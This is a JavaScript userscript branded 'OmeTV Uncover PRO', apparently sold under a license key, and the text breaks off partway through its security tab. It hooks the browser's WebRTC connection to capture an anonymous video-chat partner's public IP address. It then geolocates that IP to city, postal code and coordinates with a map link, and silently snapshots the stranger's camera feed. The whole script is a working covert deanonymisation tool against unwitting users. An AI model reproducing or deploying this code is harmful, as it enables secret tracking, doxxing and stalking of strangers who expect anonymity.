
// Developer: @redXunits

let apiKey = "yourapi"; // Insert your ipgeolocation.io API key here



const LICENSE_URL = "https://gist.githubusercontent.com/SmSystems01/8a4a5b0700713685407b61b75acccf49/raw/fa4077459e8ce43d34ebae10c8aef8b82c825aa2/license.txt";

class LicenseManager {
    constructor() {
        this.isValid = false;
        this.key = null;
        this.expiry = null;
        this.user = null;
    }

    async validate(key) {
        try {
            const response = await fetch(LICENSE_URL);
            if (!response.ok) throw new Error("Network error");
            const data = await response.text();
            const lines = data.split('\n').map(l => l.trim()).filter(l => l);
            
            for (const line of lines) {
                if (line.includes(':')) {
                    const [storedKey, expiry, user] = line.split(':');
                    if (storedKey === key.trim()) {
                        this.isValid = true;
                        this.key = key.trim();
                        this.expiry = expiry || 'lifetime';
                        this.user = user || 'Pro User';
                        return true;
                    }
                } else if (line === key.trim()) {
                    this.isValid = true;
                    this.key = key.trim();
                    this.expiry = 'lifetime';
                    this.user = 'Pro User';
                    return true;
                }
            }
            return false;
        } catch (error) {
            console.error("License validation error:", error);
            return false;
        }
    }

    getStatus() {
        return {
            valid: this.isValid,
            key: this.key,
            expiry: this.expiry,
            user: this.user
        };
    }
}

const license = new LicenseManager();



const panel = document.createElement('div');
panel.id = 'omePanel';
panel.style.cssText = `
    position: fixed;
    top: 20px;
    right: 20px;
    width: 560px;
    min-height: 480px;
    background: linear-gradient(160deg, #0a0a12 0%, #14141f 40%, #0f1a2e 100%);
    color: #ffffff;
    border: 1px solid rgba(255, 255, 255, 0.06);
    border-radius: 24px;
    padding: 0;
    z-index: 99999;
    font-family: 'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
    font-size: 14px;
    box-shadow: 0 30px 100px rgba(0, 0, 0, 0.95), 
                0 0 0 1px rgba(255, 255, 255, 0.03) inset,
                0 0 80px rgba(0, 100, 255, 0.03);
    user-select: none;
    cursor: move;
    overflow: hidden;
    backdrop-filter: blur(30px);
    transition: all 0.4s cubic-bezier(0.4, 0, 0.2, 1);
`;



panel.innerHTML = `
    <!-- ====== HEADER ====== -->
    <div id="header" style="
        padding: 20px 26px;
        background: linear-gradient(135deg, rgba(15, 15, 40, 0.98), rgba(5, 15, 40, 0.98));
        border-bottom: 1px solid rgba(100, 200, 255, 0.06);
        display: flex;
        justify-content: space-between;
        align-items: center;
        cursor: move;
        border-radius: 24px 24px 0 0;
        position: relative;
        overflow: hidden;
    ">
        <div style="position: absolute; top: -50%; left: -20%; width: 200%; height: 200%; background: radial-gradient(circle at 30% 50%, rgba(0, 200, 255, 0.04), transparent 70%); pointer-events: none;"></div>
        <div style="position: absolute; top: 0; right: 0; width: 300px; height: 300px; background: radial-gradient(circle at 80% 20%, rgba(168, 85, 247, 0.03), transparent 70%); pointer-events: none;"></div>
        
        <div style="display: flex; align-items: center; gap: 14px; position: relative; z-index: 1;">
            <div style="position: relative;">
                <span style="
                    display: inline-block;
                    width: 14px;
                    height: 14px;
                    background: linear-gradient(135deg, #00ff88, #00cc66);
                    border-radius: 50%;
                    box-shadow: 0 0 30px #00ff88, 0 0 80px rgba(0, 255, 136, 0.15);
                    animation: pulse 1.5s infinite;
                "></span>
                <span style="
                    position: absolute;
                    top: -4px;
                    right: -4px;
                    width: 20px;
                    height: 20px;
                    border-radius: 50%;
                    background: rgba(0, 255, 136, 0.1);
                    animation: ripple 2s infinite;
                "></span>
            </div>
            <div>
                <strong style="
                    font-size: 20px;
                    font-weight: 800;
                    background: linear-gradient(135deg, #00d2ff, #3a7bd5, #a855f7, #ec4899);
                    -webkit-background-clip: text;
                    -webkit-text-fill-color: transparent;
                    letter-spacing: 0.3px;
                    text-shadow: 0 0 60px rgba(0, 210, 255, 0.1);
                ">OmeTV Uncover PRO</strong>
            </div>
            <span style="
                font-size: 9px;
                background: linear-gradient(135deg, rgba(0, 255, 136, 0.15), rgba(168, 85, 247, 0.15));
                color: #a855f7;
                padding: 3px 12px;
                border-radius: 9999px;
                border: 1px solid rgba(168, 85, 247, 0.15);
                -webkit-text-fill-color: #a855f7;
                font-weight: 700;
                letter-spacing: 0.5px;
                text-transform: uppercase;
            ">v5.0</span>
        </div>

        <div style="display: flex; gap: 6px; align-items: center; position: relative; z-index: 1;">
            <span id="status" style="
                color: #666;
                font-size: 10px;
                padding: 4px 14px;
                background: rgba(255,255,255,0.03);
                border-radius: 9999px;
                border: 1px solid rgba(255,255,255,0.04);
                transition: all 0.4s;
                font-weight: 500;
                letter-spacing: 0.3px;
            ">
                ⚡ Waiting
            </span>
            <button id="minBtn" style="
                width: 34px; height: 34px;
                border: none;
                border-radius: 10px;
                background: rgba(255,255,255,0.03);
                color: #888;
                cursor: pointer;
                font-size: 18px;
                transition: all 0.3s;
                display: flex;
                align-items: center;
                justify-content: center;
                backdrop-filter: blur(5px);
                border: 1px solid rgba(255,255,255,0.03);
            " onmouseover="this.style.background='rgba(255,255,255,0.06)'; this.style.color='#fff'" onmouseout="this.style.background='rgba(255,255,255,0.03)'; this.style.color='#888'">−</button>
            <button id="closeBtn" style="
                width: 34px; height: 34px;
                border: none;
                border-radius: 10px;
                background: rgba(255,255,255,0.03);
                color: #888;
                cursor: pointer;
                font-size: 16px;
                transition: all 0.3s;
                display: flex;
                align-items: center;
                justify-content: center;
                backdrop-filter: blur(5px);
                border: 1px solid rgba(255,255,255,0.03);
            " onmouseover="this.style.background='rgba(255,50,50,0.12)'; this.style.color='#ff4444'; this.style.borderColor='rgba(255,50,50,0.1)'" onmouseout="this.style.background='rgba(255,255,255,0.03)'; this.style.color='#888'; this.style.borderColor='rgba(255,255,255,0.03)'">✕</button>
        </div>
    </div>

    <!-- ====== LICENSE SECTION ====== -->
    <div id="licenseSection" style="
        padding: 16px 26px;
        background: rgba(0,0,0,0.35);
        border-bottom: 1px solid rgba(255,255,255,0.03);
        display: flex;
        gap: 10px;
        align-items: center;
        backdrop-filter: blur(10px);
    ">
        <div style="flex: 1; position: relative;">
            <input id="licenseInput" type="password" placeholder="🔑 Enter License Key" style="
                width: 100%;
                padding: 11px 18px;
                border-radius: 12px;
                border: 1px solid rgba(255,255,255,0.05);
                background: rgba(255,255,255,0.03);
                color: #fff;
                font-size: 13px;
                outline: none;
                transition: all 0.3s;
                font-family: inherit;
                letter-spacing: 0.5px;
            " onfocus="this.style.borderColor='rgba(0,200,255,0.2)'; this.style.boxShadow='0 0 30px rgba(0,200,255,0.04)'" onblur="this.style.borderColor='rgba(255,255,255,0.05)'; this.style.boxShadow='none'">
            <span style="
                position: absolute;
                right: 14px;
                top: 50%;
                transform: translateY(-50%);
                font-size: 16px;
                opacity: 0.2;
            ">🔒</span>
        </div>
        <button id="activateBtn" style="
            padding: 11px 28px;
            background: linear-gradient(135deg, #00d2ff, #3a7bd5);
            border: none;
            border-radius: 12px;
            color: #fff;
            font-weight: 700;
            font-size: 13px;
            cursor: pointer;
            transition: all 0.3s;
            box-shadow: 0 4px 25px rgba(0, 210, 255, 0.15);
            font-family: inherit;
            letter-spacing: 0.3px;
            white-space: nowrap;
        " onmouseover="this.style.transform='scale(1.03)'; this.style.boxShadow='0 6px 40px rgba(0, 210, 255, 0.25)'" onmouseout="this.style.transform='scale(1)'; this.style.boxShadow='0 4px 25px rgba(0, 210, 255, 0.15)'">
            🔓 Activate
        </button>
    </div>

    <!-- ====== TAB SYSTEM ====== -->
    <div style="
        display: flex;
        border-bottom: 1px solid rgba(255,255,255,0.04);
        background: rgba(0,0,0,0.2);
        padding: 0 20px;
        gap: 2px;
    ">
        <button class="tabBtn active" data-tab="info" style="
            padding: 12px 20px;
            background: transparent;
            border: none;
            color: #888;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
            font-family: inherit;
            border-bottom: 2px solid transparent;
            letter-spacing: 0.3px;
        " onmouseover="this.style.color='#fff'" onmouseout="this.style.color='#888'">📊 Info</button>
        <button class="tabBtn" data-tab="geo" style="
            padding: 12px 20px;
            background: transparent;
            border: none;
            color: #888;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
            font-family: inherit;
            border-bottom: 2px solid transparent;
            letter-spacing: 0.3px;
        " onmouseover="this.style.color='#fff'" onmouseout="this.style.color='#888'">🌍 Geo</button>
        <button class="tabBtn" data-tab="security" style="
            padding: 12px 20px;
            background: transparent;
            border: none;
            color: #888;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
            font-family: inherit;
            border-bottom: 2px solid transparent;
            letter-spacing: 0.3px;
        " onmouseover="this.style.color='#fff'" onmouseout="this.style.color='#888'">🛡️ Security</button>
        <button class="tabBtn" data-tab="network" style="
            padding: 12px 20px;
            background: transparent;
            border: none;
            color: #888;
            font-size: 12px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
            font-family: inherit;
            border-bottom: 2px solid transparent;
            letter-spacing: 0.3px;
        " onmouseover="this.style.color='#fff'" onmouseout="this.style.color='#888'">🌐 Network</button>
    </div>

    <!-- ====== CONTENT AREA ====== -->
    <div id="contentArea" style="
        position: relative;
        min-height: 300px;
    ">

        <!-- ====== TAB: INFO ====== -->
        <div id="tabInfo" class="tabContent" style="display: block; padding: 0;">
            <div id="snapshotContainer" style="
                padding: 16px 24px 0 24px;
                display: none;
                text-align: center;
            ">
                <div style="
                    position: relative;
                    display: inline-block;
                    border-radius: 16px;
                    overflow: hidden;
                    box-shadow: 0 8px 50px rgba(0,0,0,0.7), 0 0 0 1px rgba(255,255,255,0.04);
                    transition: all 0.3s;
                ">
                    <img id="snapshotImg" style="
                        width: 240px;
                        height: 240px;
                        object-fit: cover;
                        display: block;
                    ">
                    <div style="
                        position: absolute;
                        bottom: 12px;
                        right: 14px;
                        background: rgba(0,0,0,0.8);
                        padding: 4px 14px;
                        border-radius: 8px;
                        font-size: 9px;
                        color: #666;
                        backdrop-filter: blur(10px);
                        border: 1px solid rgba(255,255,255,0.04);
                        font-weight: 600;
                        letter-spacing: 0.5px;
                    ">📸 SNAPSHOT</div>
                </div>
            </div>

            <div id="info" style="
                padding: 20px 24px 24px 24px;
                line-height: 2;
                color: #ccc;
                min-height: 200px;
                font-size: 13.5px;
            ">
                <div style="text-align: center; color: #555; padding: 50px 0;">
                    <span style="font-size: 42px; display: block; margin-bottom: 14px;">🎯</span>
                    <div style="font-weight: 500; color: #666; font-size: 16px;">Waiting for connection...</div>
                    <div style="font-size: 12px; color: #333; margin-top: 6px;">IP will appear automatically</div>
                    <div style="font-size: 11px; color: #222; margin-top: 4px;">🔐 License required for full features</div>
                </div>
            </div>
        </div>

        <!-- ====== TAB: GEO ====== -->
        <div id="tabGeo" class="tabContent" style="display: none; padding: 20px 24px 24px 24px;">
            <div id="geoContent" style="text-align: center; color: #444; padding: 40px 0;">
                <span style="font-size: 36px; display: block; margin-bottom: 12px;">🗺️</span>
                <div style="font-weight: 400; color: #555;">Geo data will appear here</div>
                <div style="font-size: 12px; color: #333;">Connect to view location</div>
            </div>
        </div>

        <!-- ====== TAB: SECURITY ====== -->
        <div id="tabSecurity" class="tabContent" style="display: none; padding: 20px 24px 24px 24px;">
            <div id="securityContent" style="text-align: center; color: #444; padding: 40px 0;">
                <span style="font-size: 36px; display: block; margin-bottom: 12px;">🛡️</span>
                <div style="font-weight: 400; color: #555;">Security analysis ready</div>
                <div style="font-size: 12px; color: #333;">Waiting for connection</div>
            </div>
        </div>

        <!-- ====== TAB: NETWORK ====== -->
        <div id="tabNetwork" class="tabContent" style="display: none; padding: 20px 24px 24px 24px;">
            <div id="networkContent" style="text-align: center; color: #444; padding: 40px 0;">
                <span style="font-size: 36px; display: block; margin-bottom: 12px;">🌐</span>
                <div style="font-weight: 400; color: #555;">Network diagnostics</div>
                <div style="font-size: 12px; color: #333;">Awaiting data</div>
            </div>
        </div>
    </div>

    <!-- ====== FOOTER ====== -->
    <div style="
        padding: 12px 26px;
        border-top: 1px solid rgba(255,255,255,0.03);
        display: flex;
        justify-content: space-between;
        align-items: center;
        background: rgba(0,0,0,0.3);
        backdrop-filter: blur(10px);
    ">
        <span style="font-size: 10px; color: #444; font-weight: 500;">
            🔒 Encrypted • <span style="color: #555;">@redXunits</span>
            <span style="color: #333; margin-left: 12px;">|</span>
            <span style="color: #444;">⚡ Enhanced by @Anonyme0001s_bot</span>
        </span>
        <span style="display: flex; gap: 14px; align-items: center;">
            <span id="userBadge" style="font-size: 9px; color: #555; background: rgba(255,255,255,0.02); padding: 3px 12px; border-radius: 9999px; border: 1px solid rgba(255,255,255,0.03);">🔓 Guest</span>
            <span id="timestamp" style="font-size: 10px; color: #333; font-weight: 300;">${new Date().toLocaleTimeString()}</span>
        </span>
    </div>
`;

document.body.appendChild(panel);



const style = document.createElement('style');
style.textContent = `
    @keyframes pulse {
        0%, 100% { opacity: 1; transform: scale(1); }
        50% { opacity: 0.6; transform: scale(1.2); }
    }
    
    @keyframes ripple {
        0% { transform: scale(1); opacity: 1; }
        100% { transform: scale(2.5); opacity: 0; }
    }
    
    @keyframes glowPulse {
        0% { box-shadow: 0 0 5px rgba(0, 255, 136, 0.15), 0 0 20px rgba(0, 255, 136, 0.03); }
        50% { box-shadow: 0 0 25px rgba(0, 255, 136, 0.25), 0 0 60px rgba(0, 255, 136, 0.05); }
        100% { box-shadow: 0 0 5px rgba(0, 255, 136, 0.15), 0 0 20px rgba(0, 255, 136, 0.03); }
    }
    
    @keyframes slideIn {
        from { opacity: 0; transform: translateY(12px); }
        to { opacity: 1; transform: translateY(0); }
    }
    
    @keyframes fadeIn {
        from { opacity: 0; }
        to { opacity: 1; }
    }
    
    .tabBtn.active {
        color: #fff !important;
        border-bottom-color: #00d2ff !important;
        box-shadow: 0 2px 20px rgba(0, 210, 255, 0.05);
    }
    
    .tabBtn:hover {
        color: #ddd !important;
    }
    
    .info-item {
        animation: slideIn 0.3s ease-out forwards;
    }
    
    .badge {
        display: inline-block;
        padding: 2px 12px;
        border-radius: 9999px;
        font-size: 10px;
        font-weight: 600;
        margin-left: 6px;
        letter-spacing: 0.3px;
    }
    .badge-success { background: rgba(0, 255, 136, 0.08); color: #00ff88; border: 1px solid rgba(0, 255, 136, 0.06); }
    .badge-warning { background: rgba(255, 200, 0, 0.08); color: #ffc800; border: 1px solid rgba(255, 200, 0, 0.06); }
    .badge-danger { background: rgba(255, 50, 50, 0.08); color: #ff4444; border: 1px solid rgba(255, 50, 50, 0.06); }
    .badge-info { background: rgba(0, 200, 255, 0.08); color: #00ccff; border: 1px solid rgba(0, 200, 255, 0.06); }
    .badge-purple { background: rgba(168, 85, 247, 0.08); color: #a855f7; border: 1px solid rgba(168, 85, 247, 0.06); }
    
    .glow-text {
        text-shadow: 0 0 40px rgba(0, 210, 255, 0.08);
    }
    
    .data-row {
        display: flex;
        justify-content: space-between;
        padding: 5px 0;
        border-bottom: 1px solid rgba(255,255,255,0.02);
        transition: all 0.2s;
    }
    
    .data-row:hover {
        background: rgba(255,255,255,0.02);
        margin: 0 -6px;
        padding-left: 6px;
        padding-right: 6px;
        border-radius: 4px;
    }
    
    .data-label {
        color: #555;
        font-size: 10.5px;
        text-transform: uppercase;
        letter-spacing: 0.5px;
        font-weight: 600;
    }
    
    .data-value {
        color: #eee;
        font-weight: 500;
        text-align: right;
        font-size: 13px;
    }
    
    .data-value.green { color: #00ff88; }
    .data-value.blue { color: #00ccff; }
    .data-value.purple { color: #a855f7; }
    .data-value.gold { color: #ffc800; }
    .data-value.red { color: #ff4444; }
    
    /* Scrollbar */
    ::-webkit-scrollbar {
        width: 4px;
    }
    ::-webkit-scrollbar-track {
        background: transparent;
    }
    ::-webkit-scrollbar-thumb {
        background: rgba(255,255,255,0.06);
        border-radius: 10px;
    }
    ::-webkit-scrollbar-thumb:hover {
        background: rgba(255,255,255,0.1);
    }
    
    .tabContent {
        animation: fadeIn 0.25s ease-out;
    }
    
    .glow-border {
        position: relative;
    }
    .glow-border::after {
        content: '';
        position: absolute;
        inset: -1px;
        border-radius: inherit;
        padding: 1px;
        background: linear-gradient(135deg, rgba(0,210,255,0.1), transparent);
        -webkit-mask: linear-gradient(#fff 0 0) content-box, linear-gradient(#fff 0 0);
        -webkit-mask-composite: xor;
        mask-composite: exclude;
        pointer-events: none;
    }
`;

document.head.appendChild(style);



const info = document.getElementById("info");
const minBtn = document.getElementById("minBtn");
const closeBtn = document.getElementById("closeBtn");
const snapshotContainer = document.getElementById("snapshotContainer");
const snapshotImg = document.getElementById("snapshotImg");
const statusEl = document.getElementById("status");
const licenseInput = document.getElementById("licenseInput");
const activateBtn = document.getElementById("activateBtn");
const licenseSection = document.getElementById("licenseSection");
const userBadge = document.getElementById("userBadge");
const tabBtns = document.querySelectorAll('.tabBtn');
const tabContents = {
    info: document.getElementById('tabInfo'),
    geo: document.getElementById('tabGeo'),
    security: document.getElementById('tabSecurity'),
    network: document.getElementById('tabNetwork')
};

let minimized = false;
let collectedData = {};
let isLicensed = false;
let currentIp = null;
let geoData = {};



activateBtn.addEventListener('click', async () => {
    const key = licenseInput.value.trim();
    if (!key) {
        licenseInput.style.borderColor = 'rgba(255,50,50,0.3)';
        licenseInput.style.boxShadow = '0 0 30px rgba(255,50,50,0.06)';
        setTimeout(() => {
            licenseInput.style.borderColor = 'rgba(255,255,255,0.05)';
            licenseInput.style.boxShadow = 'none';
        }, 1500);
        return;
    }

    activateBtn.textContent = '⏳ Checking...';
    activateBtn.disabled = true;
    activateBtn.style.opacity = '0.7';

    const valid = await license.validate(key);

    if (valid) {
        isLicensed = true;
        licenseSection.style.display = 'none';
        statusEl.innerHTML = '🔓 Licensed';
        statusEl.style.color = '#00ff88';
        statusEl.style.borderColor = 'rgba(0,255,136,0.15)';
        userBadge.innerHTML = `🟢 ${license.user}`;
        userBadge.style.color = '#00ff88';
        userBadge.style.borderColor = 'rgba(0,255,136,0.08)';
        console.log('%c✅ License activated successfully', 'color: #00ff88; font-size: 14px; font-weight: 700;');
        console.log(`%c👤 User: ${license.user}`, 'color: #888;');
        console.log(`%c🔑 Key: ${license.key.substring(0, 12)}...`, 'color: #555;');
        console.log(`%c📅 Expiry: ${license.expiry}`, 'color: #555;');
    } else {
        licenseInput.style.borderColor = 'rgba(255,50,50,0.3)';
        licenseInput.style.boxShadow = '0 0 30px rgba(255,50,50,0.06)';
        licenseInput.value = '';
        licenseInput.placeholder = '❌ Invalid license key';
        setTimeout(() => {
            licenseInput.placeholder = '🔑 Enter License Key';
            licenseInput.style.borderColor = 'rgba(255,255,255,0.05)';
            licenseInput.style.boxShadow = 'none';
        }, 2500);
    }

    activateBtn.textContent = '🔓 Activate';
    activateBtn.disabled = false;
    activateBtn.style.opacity = '1';
});

licenseInput.addEventListener('keypress', (e) => {
    if (e.key === 'Enter') activateBtn.click();
});



tabBtns.forEach(btn => {
    btn.addEventListener('click', () => {
        tabBtns.forEach(b => b.classList.remove('active'));
        btn.classList.add('active');
        
        const tab = btn.dataset.tab;
        Object.keys(tabContents).forEach(key => {
            tabContents[key].style.display = key === tab ? 'block' : 'none';
        });
    });
});



minBtn.onclick = () => {
    minimized = !minimized;
    const panel = document.getElementById('omePanel');
    if (minimized) {
        panel.style.minHeight = '60px';
        panel.style.width = '200px';
        document.getElementById('contentArea').style.display = 'none';
        document.querySelector('#header + div').style.display = 'none';
        document.querySelector('.tabBtn').parentElement.style.display = 'none';
        minBtn.textContent = '+';
    } else {
        panel.style.minHeight = '480px';
        panel.style.width = '560px';
        document.getElementById('contentArea').style.display = 'block';
        document.querySelector('#header + div').style.display = 'flex';
        document.querySelector('.tabBtn').parentElement.style.display = 'flex';
        minBtn.textContent = '−';
    }
};

closeBtn.onclick = () => {
    if (confirm('❌ Close OmeTV Uncover PRO?')) {
        document.getElementById('omePanel').remove();
    }
};



let isDragging = false, offsetX, offsetY;
const header = document.getElementById("header");

header.addEventListener('mousedown', e => {
    if (e.target.closest('button')) return;
    isDragging = true;
    const panel = document.getElementById('omePanel');
    offsetX = e.clientX - panel.offsetLeft;
    offsetY = e.clientY - panel.offsetTop;
    panel.style.cursor = 'grabbing';
});

document.addEventListener('mousemove', e => {
    if (!isDragging) return;
    const panel = document.getElementById('omePanel');
    panel.style.left = (e.clientX - offsetX) + "px";
    panel.style.top = (e.clientY - offsetY) + "px";
    panel.style.right = "auto";
});

document.addEventListener('mouseup', () => {
    isDragging = false;
    const panel = document.getElementById('omePanel');
    panel.style.cursor = 'move';
});



window.oRTCPeerConnection = window.oRTCPeerConnection || window.RTCPeerConnection;
window.RTCPeerConnection = function(...args) {
    const pc = new window.oRTCPeerConnection(...args);
    
    pc.oaddIceCandidate = pc.addIceCandidate;
    pc.addIceCandidate = function(iceCandidate, ...rest) {
        if (iceCandidate?.candidate) {
            const fields = iceCandidate.candidate.split(" ");
            const ip = fields[4];
            const type = fields[7];
            if (ip && type === "srflx" && /^\d+\.\d+\.\d+\.\d+$/.test(ip)) {
                if (isLicensed) {
                    currentIp = ip;
                    statusEl.innerHTML = `🌐 ${ip}`;
                    statusEl.style.color = '#00ff88';
                    statusEl.style.borderColor = 'rgba(0,255,136,0.1)';
                    getLocation(ip);
                } else {
                    statusEl.innerHTML = '🔒 License required';
                    statusEl.style.color = '#ffc800';
                    statusEl.style.borderColor = 'rgba(255,200,0,0.1)';
                }
            }
        }
        return pc.oaddIceCandidate(iceCandidate, ...rest);
    };
    return pc;
};



function takeSnapshot() {
    const remoteVideo = getRemoteVideo();
    if (!remoteVideo || remoteVideo.readyState < 2) return;

    try {
        const vw = remoteVideo.videoWidth;
        const vh = remoteVideo.videoHeight;
        const size = Math.min(vw, vh);
        const canvas = document.createElement("canvas");
        canvas.width = size;
        canvas.height = size;
        const ctx = canvas.getContext("2d");
        const xOff = (vw - size) / 2;
        const yOff = (vh - size) / 2;
        ctx.drawImage(remoteVideo, xOff, yOff, size, size, 0, 0, size, size);
        snapshotImg.src = canvas.toDataURL("image/jpeg", 0.92);
        snapshotContainer.style.display = "block";
        snapshotContainer.style.animation = 'slideIn 0.3s ease-out';
    } catch (err) {
        console.error("Snapshot error:", err);
    }
}

function getRemoteVideo() {
    return document.querySelector('video#remote-video') ||
           document.querySelector('video:not([muted])') ||
           document.querySelectorAll('video')[1] ||
           document.querySelector('video[autoplay]') ||
           document.querySelector('video');
}



async function getLocation(ip) {
    if (!isLicensed) return;
    
    const infoDiv = document.getElementById('info');
    const geoDiv = document.getElementById('geoContent');
    const securityDiv = document.getElementById('securityContent');
    const networkDiv = document.getElementById('networkContent');
    
    infoDiv.innerHTML = `
        <div style="text-align: center; padding: 35px 0;">
            <span style="font-size: 34px; display: block; margin-bottom: 12px;">⏳</span>
            <span style="color: #666; font-weight: 400; font-size: 14px;">Fetching intelligence data...</span>
            <div style="font-size: 11px; color: #333; margin-top: 4px;">${ip}</div>
        </div>
    `;
    
    geoDiv.innerHTML = `<div style="text-align: center; color: #444; padding: 30px 0;">⏳ Loading geo data...</div>`;
    securityDiv.innerHTML = `<div style="text-align: center; color: #444; padding: 30px 0;">⏳ Analyzing security...</div>`;
    networkDiv.innerHTML = `<div style="text-align: center; color: #444; padding: 30px 0;">⏳ Gathering network info...</div>`;

    try {
        const res = await fetch(`https://api.ipgeolocation.io/ipgeo?apiKey=${apiKey}&ip=${ip}`);
        const data = await res.json();
        geoData = data;
        collectedData = data;

        // ====== TAB: INFO ======
        const infoHtml = `
            <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 6px 20px; animation: slideIn 0.3s ease-out;">
                <div>
                    <div class="data-row">
                        <span class="data-label">🌐 IP Address</span>
                        <span class="data-value green" style="font-weight: 700; font-size: 14px;">${ip}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🏳️ Country</span>
                        <span class="data-value">${data.country_name || 'N/A'} ${data.country_flag || ''}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🏙️ Region</span>
                        <span class="data-value">${data.state_prov || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">📍 City</span>
                        <span class="data-value blue" style="font-weight: 600;">${data.city || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🏢 ISP</span>
                        <span class="data-value" style="font-size: 12px;">${data.isp || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🏛️ Organization</span>
                        <span class="data-value" style="font-size: 11px; color: #777;">${data.organization || 'N/A'}</span>
                    </div>
                </div>
                <div>
                    <div class="data-row">
                        <span class="data-label">🌍 Coordinates</span>
                        <span class="data-value purple" style="font-weight: 500;">${data.latitude || 'N/A'}, ${data.longitude || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🕐 Timezone</span>
                        <span class="data-value">${data.time_zone?.name || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">⏰ UTC Offset</span>
                        <span class="data-value gold">${data.time_zone?.offset || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🕒 Local Time</span>
                        <span class="data-value gold" style="font-weight: 600;">${data.time_zone?.current_time || 'N/A'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">🗣️ Languages</span>
                        <span class="data-value">${data.languages || 'Unknown'}</span>
                    </div>
                    <div class="data-row">
                        <span class="data-label">💰 Currency</span>
                        <span class="data-value">${data.currency?.name || 'N/A'} (${data.currency?.code || ''})</span>
                    </div>
                </div>
            </div>
            <div style="margin-top: 12px; padding-top: 10px; border-top: 1px solid rgba(255,255,255,0.03); display: flex; justify-content: space-between; font-size: 10px; color: #333;">
                <span>🕒 ${new Date().toLocaleString()}</span>
                <span>🔒 ${data.security?.is_proxy ? '⚠️ Proxy' : '✅ Direct'}</span>
                <span>📡 ${data.asn?.asn || ''}</span>
            </div>
            <div style="margin-top: 6px; text-align: center;">
                <a href="https://www.google.com/maps?q=${data.latitude || 0},${data.longitude || 0}" target="_blank" style="
                    color: #555;
                    text-decoration: none;
                    font-size: 10px;
                    transition: all 0.3s;
                    border-bottom: 1px solid rgba(255,255,255,0.04);
                    padding-bottom: 2px;
                " onmouseover="this.style.color='#00ccff'; this.style.borderColor='rgba(0,200,255,0.2)'" onmouseout="this.style.color='#555'; this.style.borderColor='rgba(255,255,255,0.04)'">
                    📍 View on Google Maps
                </a>
            </div>
        `;
        infoDiv.innerHTML = infoHtml;

        // ====== TAB: GEO ======
        const geoHtml = `
            <div style="animation: slideIn 0.3s ease-out;">
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 6px 16px;">
                    <div>
                        <div class="data-row">
                            <span class="data-label">🌍 Continent</span>
                            <span class="data-value">${data.continent_name || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🏳️ Country</span>
                            <span class="data-value">${data.country_name || 'N/A'} ${data.country_flag || ''}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🏙️ State/Region</span>
                            <span class="data-value">${data.state_prov || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📍 City</span>
                            <span class="data-value blue" style="font-weight: 600;">${data.city || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📮 Postal Code</span>
                            <span class="data-value">${data.zipcode || 'N/A'}</span>
                        </div>
                    </div>
                    <div>
                        <div class="data-row">
                            <span class="data-label">🗺️ Latitude</span>
                            <span class="data-value purple">${data.latitude || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🗺️ Longitude</span>
                            <span class="data-value purple">${data.longitude || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🌐 Timezone</span>
                            <span class="data-value gold">${data.time_zone?.name || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">⏰ UTC Offset</span>
                            <span class="data-value gold">${data.time_zone?.offset || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🕒 Local Time</span>
                            <span class="data-value gold" style="font-weight: 600;">${data.time_zone?.current_time || 'N/A'}</span>
                        </div>
                    </div>
                </div>
                <div style="margin-top: 14px; padding: 12px; background: rgba(0,0,0,0.2); border-radius: 10px; border: 1px solid rgba(255,255,255,0.03);">
                    <div style="font-size: 10px; color: #444; text-transform: uppercase; letter-spacing: 0.5px; margin-bottom: 4px;">📍 Location Map</div>
                    <div style="font-size: 11px; color: #555;">
                        <a href="https://www.google.com/maps?q=${data.latitude || 0},${data.longitude || 0}" target="_blank" style="color: #00ccff; text-decoration: none;" onmouseover="this.style.textDecoration='underline'">Click to open in Google Maps →</a>
                    </div>
                </div>
            </div>
        `;
        geoDiv.innerHTML = geoHtml;

        // ====== TAB: SECURITY ======
        const securityHtml = `
            <div style="animation: slideIn 0.3s ease-out;">
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 6px 16px;">
                    <div>
                        <div class="data-row">
                            <span class="data-label">🛡️ Proxy</span>
                            <span class="data-value ${data.security?.is_proxy ? 'red' : 'green'}">${data.security?.is_proxy ? '⚠️ Detected' : '✅ Clean'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🔒 VPN</span>
                            <span class="data-value ${data.security?.is_vpn ? 'red' : 'green'}">${data.security?.is_vpn ? '⚠️ Detected' : '✅ Clean'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🌐 Tor</span>
                            <span class="data-value ${data.security?.is_tor ? 'red' : 'green'}">${data.security?.is_tor ? '⚠️ Detected' : '✅ Clean'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📊 Risk Score</span>
                            <span class="data-value ${data.security?.risk_score > 50 ? 'red' : 'green'}">${data.security?.risk_score || 'N/A'}</span>
                        </div>
                    </div>
                    <div>
                        <div class="data-row">
                            <span class="data-label">📍 Geolocation</span>
